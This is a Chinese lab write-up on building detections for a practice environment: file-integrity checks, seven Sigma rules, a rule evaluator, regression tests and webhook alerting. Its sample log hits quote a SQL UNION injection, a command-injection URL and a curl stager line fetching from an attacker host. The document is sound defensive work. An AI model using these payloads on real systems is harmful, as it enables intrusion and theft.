# 第五步：检测工程化（文件完整性 + Sigma 规则包）

日期：2026-12-13

## 这一步解决什么问题

第四步结束时有两个明显的缺口：

1. **落盘的东西查不到**。db 容器磁盘上那个 `lab-proof.txt` 是我手工翻出来的，日志里完全没有。
2. **规则只活在一个 bash 脚本里**。`step4-detect.sh` 能跑，但换到真实 SIEM 就得重写。

这一步把这两块补上：文件完整性检查 + 标准格式的 Sigma 规则包。

## 1. 文件完整性检查（FIM）

脚本：`scripts/fim-check.sh`，盯两个最容易被写文件的地方：

| 目录 | 为什么盯它 |
|---|---|
| web 的 `/var/www/html` | 攻击者落 webshell 会在这里多出文件 |
| db 的 `/var/lib/mysql-files` | 拿到 FILE 权限后能往这里写文件（第三步演示过） |

做法很土但有效：对目录里每个文件算 sha256，排序后存成基线；每次检查重算一遍，和基线逐行比对。
基线放在宿主机的 `/root/lab/state/`，容器里的攻击者碰不到——这点很重要，
否则攻击者把基线一起改了，检查就形同虚设。

```bash
bash /root/lab/scripts/fim-check.sh --baseline   # 建基线
bash /root/lab/scripts/fim-check.sh              # 检查，有变化退出码 1
```

### 实测

往 web 站点目录和 db 的 mysql-files 各塞一个文件，然后检查：

```
=== 文件完整性检查 ===
  [web] !!! 有变化（/var/www/html）
      新增: f1c7fcf649904297421445801408184fb9f77ae6a3339ae8ca2dbcdaf58a1371  /var/www/html/upload-test.php
      （确认无误后跑 bash /root/lab/scripts/fim-check.sh --baseline 重建基线）
  [db-files] !!! 有变化（/var/lib/mysql-files）
      新增: 961c66024bd9b98e5c48575ff1eb4b82e8251f8349f8c805f566658077e5f08b  /var/lib/mysql-files/fim-test.txt
结论：发现变化，需要人工确认
退出码：1
```

清掉文件、重建基线后又回到：

```
  [web] 无变化（11 个文件）
  [db-files] 无变化（0 个文件）
结论：一致
```

### 局限

- 是**定时抽查**，不是实时监控（要做到实时得上 inotify / auditd / EDR）。
- 只覆盖这两个目录；真实环境得把站点、配置、计划任务、启动项都纳入。
- 比对的是 sha256，能发现"多出来/少了/内容变了"，看不出"谁改的"——那要靠日志关联。

## 2. Sigma 规则包

`detection/sigma/` 下面 7 条规则，对应检测脚本里的 16 条规则：

| 文件 | 对应 | 级别 | 盯的是什么 |
|---|---|---|---|
| `web-sql-injection.yml` | R1 / R2 / R9 | high | URI 里的注入特征 |
| `web-command-injection.yml` | R15 | critical | 命令分隔符进了 URL 参数 |
| `web-stager-download.yml` | R16 | critical | 命令注入后拉脚本执行 |
| `web-login-bruteforce.yml` | R4 | medium | 登录接口高频失败 |
| `mysql-remote-root-connect.yml` | R10 | medium | root 从远程连库 |
| `mysql-sensitive-query.yml` | R11 / R12 | high | 查系统表、机密表、读写文件 |
| `files-secret-download.yml` | R14 | high | 文档类文件被下载 |

每条都是标准 Sigma 结构（`logsource` / `detection` / `level` / `tags`），
Elastic 可以直接 Import，Splunk 用 `sigma convert -t splunk` 转 SPL。

### 校验

用 pyyaml 逐条解析，确认结构合法：

```
用 python3 + pyyaml 校验
  [OK] files-secret-download.yml        high      文件服务器上的机密文档被下载
  [OK] mysql-remote-root-connect.yml    medium    MySQL 出现远程 root 连接
  [OK] mysql-sensitive-query.yml        high      MySQL 敏感查询（系统表、机密表、文件读写）
  [OK] web-command-injection.yml        critical  Web 参数中的命令注入特征
  [OK] web-login-bruteforce.yml         medium    登录接口短时间内大量失败
  [OK] web-sql-injection.yml            high      Web 访问日志中的 SQL 注入尝试
  [OK] web-stager-download.yml          critical  Web 参数里出现下载执行（落地脚本）
共 7 条通过
```

### 实跑验证（用真实日志，不是只看格式）

只做 YAML 校验只能说明"格式对"，说明不了"逻辑会在本环境命中"。
所以写了个极简评估器 `scripts/sigma-check.py`：解析 `central.log`，把 7 条规则套上去，看它们到底抓不抓得到东西。

```bash
python3 /root/lab/scripts/sigma-check.py
```

```
=== 日志解析：web/files/app 事件 1133 条，数据库审计事件 20758 条 ===

规则文件                               级别          命中  说明
--------------------------------------------------------------------------------
files-secret-download.yml          high        15  例: /%E5%91%98%E5%B7%A5%E8%96%AA%E9%85%AC%E8%A1%A8.csv
mysql-remote-root-connect.yml      medium     496  例: root@10.10.20.20 on corp using TCP/IP
mysql-sensitive-query.yml          high        23  例: SELECT COUNT(*) AS secrets FROM corp.secrets
web-command-injection.yml          critical    55  例: /tools.php?host=127.0.0.1%3b+id
web-login-bruteforce.yml           medium       2  按 src_ip 聚合，超过 10 次的有：10.10.10.10, 10.10.10.1
web-sql-injection.yml              high         7  例: /search.php?q=%27+UNION+SELECT+1%2c1%2cnote%2c0+FROM+secrets
web-stager-download.yml            critical     5  例: /tools.php?host=127.0.0.1%3b+curl+-s+http%3a%2f%2f10.10.10.1
--------------------------------------------------------------------------------
共 7 条规则，7 条在本环境的真实日志上命中
```

写这个评估器的过程本身也抓到两个问题：

1. **评估器 bug**：一开始把 `condition: selection and not filter_collector` 里的 `filter_collector`
   也当成"必须匹配"的条件，导致敏感查询规则命中 0 条。修法是被 `not` 排除的选择项不能进必须匹配列表。
2. **规则写窄了**：暴力破解规则原来只盯 `/login.php`，漏掉修复版 `/login.fixed.php`。
   改成 `cs-uri-stem|re: '/login(\.fixed)?\.php$'` 后两个页面都覆盖。

### 回归测试（不依赖环境）

实跑验证依赖活日志——环境一重建、日志一清，规则有没有写坏就看不出来了。
所以又加了 `tests/test_sigma.py`：喂固定的合成日志行，断言每条规则"该命中的命中、不该命中的不命中"。

```bash
python3 /root/lab/tests/test_sigma.py
```

```
合成样本：web/files 事件 7 条，数据库审计事件 5 条

  [通过] web-sql-injection.yml            命中 1（期望 1）  正常搜索不报，UNION 注入报 1 条
  [通过] web-command-injection.yml        命中 2（期望 2）  正常解析不报，命令注入和落地脚本各报 1 条
  [通过] web-stager-download.yml          命中 1（期望 1）  只有带 curl+http 的那条报
  [通过] files-secret-download.yml        命中 1（期望 1）  普通页面不报，机密文档下载报 1 条
  [通过] mysql-remote-root-connect.yml    命中 1（期望 1）  本机连接不报，远程 root 连接报 1 条
  [通过] mysql-sensitive-query.yml        命中 1（期望 1）  采集器自己的查询被过滤，只报攻击者那条
  [通过] web-login-bruteforce.yml         命中 1（期望 1）  12 次失败的 IP 报，3 次的 IP 不报（聚合阈值）

规则共 7 条，测试覆盖 7 条
结论：全部通过
```

每条用例都同时验了正例和反例：正常搜索不该报注入、正常解析不该报命令注入、
采集器自己的查询要被过滤、3 次失败的 IP 不该触发聚合阈值。
只验正例是不够的——规则写宽了照样能过。

### 老实说

- 逻辑已经用自建评估器在真实日志上跑通（7/7 命中），但**没有在真实 SIEM（Elastic / Splunk）上导入过**，
  字段名（`src_ip` / `uri` / `user_host`）和后端语法仍要按目标平台调整。
- `web-login-bruteforce.yml` 用了 Sigma 的聚合语法 `count() by src_ip`，
  不同版本 sigma-cli 支持程度不一样，导入失败就改成后端自己的聚合查询。
- 阈值（5 分钟 10 次）是拍脑袋定的，真实环境按业务量调。

## 3. 告警投递

检测脚本和 FIM 跑出来的东西，不能只等人去看。`scripts/alert.sh` 把它们汇总成一条 JSON 推出去：

```bash
WEBHOOK_URL=http://10.10.10.10:9000/hook bash /root/lab/scripts/alert.sh
```

一条告警里带四类信息：`fim`（文件完整性）、`net`（网络越权连接数）、`hits`（各检测规则的命中数）、`fim_detail`（变化详情）。
没有异常时：

```json
{"time":"2026-12-13T11:26:09Z","fim":"ok","fim_detail":"","net":"0","hits":"R1:16 R2:15 R3:32 R8:35 R9:14 R14:33 R15:91 R16:14 R10:710 R11:44 R12:40 R13:56"}
```

文件被写入时，`fim` 变成 `changed`、带上变化详情，退出码为 1（方便接 cron 报警）：

```json
{"time":"2026-12-13T10:46:24Z","fim":"changed","fim_detail":" [web] !!! 有变化（/var/www/html）; 新增: 9507…d87fd7 /var/www/html/upload-test.php;","hits":"…"}
```

每次都会落本地一份：`log/state/alerts.jsonl`，方便以后接采集器。

### 验证用的本地接收器

`scripts/webhook-receiver.py` 是个 20 行的 HTTP 服务，把收到的 POST 追加到文件。
演练环境没有外网，用它代替真实的钉钉 / 企业微信 / Slack 机器人：

```bash
docker cp scripts/webhook-receiver.py lab-attacker:/tmp/hook.py
docker exec -d lab-attacker sh -c "python3 /tmp/hook.py 9000 /tmp/alerts.jsonl"
docker exec lab-attacker cat /tmp/alerts.jsonl
```

实测两次投递都返回 HTTP 200，接收端文件里两条都在。换成真实 Webhook 时只要改 `WEBHOOK_URL`，
请求体格式按对方要求调整（钉钉/企微要包成 `{"msgtype":"text","text":{"content":…}}`）。

### 做成常驻，并且带聚合/抑制

`scripts/alertd.sh` 每 N 秒跑一次检查，但**不是每次都推**。只有这三种情况才发 Webhook：

1. 某条规则的命中数比上一轮**增加了**（只把增加的那几条报出来）；
2. 文件完整性有变化；
3. 距离上次推送超过心跳时间（默认 30 分钟，证明监控还活着）。

其余情况只在 `log/state/alertd.log` 记一行"抑制"，不打扰人。这是运维告警最基本的礼貌，
否则同一条注入每 5 分钟报一次，人很快就把它静音了。

```bash
ALERT_EVERY=300 WEBHOOK_URL=http://10.10.10.10:9000/hook bash /root/lab/scripts/alertd.sh
```

实测（间隔调成 6 秒，中间打一次命令注入）：

```
[18:56:40] 推送（规则命中增加 R1+3 R2+2 R3+13 R8+16 R9+1 R14+1 R15+26 R16+1 R10+273 R11+11 R12+18 R13+13 ）HTTP 200
[18:56:47] 抑制（无新增，距上次 7 s）
[18:56:54] 推送（规则命中增加 R15+1 ）HTTP 200
[18:57:04] 抑制（无新增，距上次 10 s）
```

四轮只推了两次：第一次是建立基线（所有规则都算新增），后面那次精确指出 `R15+1`——就是刚打的那一次注入。
接收端从 5 条变成 7 条，**没有重复轰炸**。

生产上不必自己写循环，cron 一行就够：

```
*/5 * * * * WEBHOOK_URL=... bash /root/lab/scripts/alert.sh
```

## 4. 一键验收扩到 51 项

`scripts/verify-all.sh` 加了第 8 组（检测工程化）：FIM 是否一致、Sigma 规则数量、YAML 能否解析，
外加静态检查（PHP / Shell / Python 语法）和文档自检（项数是否一致、引用的文件是否存在）。

```
========== 8. 检测工程化 ==========
  [通过] 文件完整性检查（web 站点目录 + db 文件目录）：0
  [通过] Sigma 规则文件数量：7
  [通过] Sigma 规则全部能解析（pyyaml 校验通过）

==========================================
通过 51 项，失败 0 项
结论：全部通过
```

## 还没做的

- 告警投递只有 Webhook 一种，没有邮件、工单对接；聚合是按"规则命中增量"做的，没有做跨规则关联。
- 常驻用的是 `alertd.sh` 的 `while + sleep` 循环，进程挂了不会自动拉起；生产环境应该交给 systemd / supervisor。
- FIM 没有实时化（inotify / auditd）。
- 没有进程和网络连接层面的检测（那是 EDR 的活）。
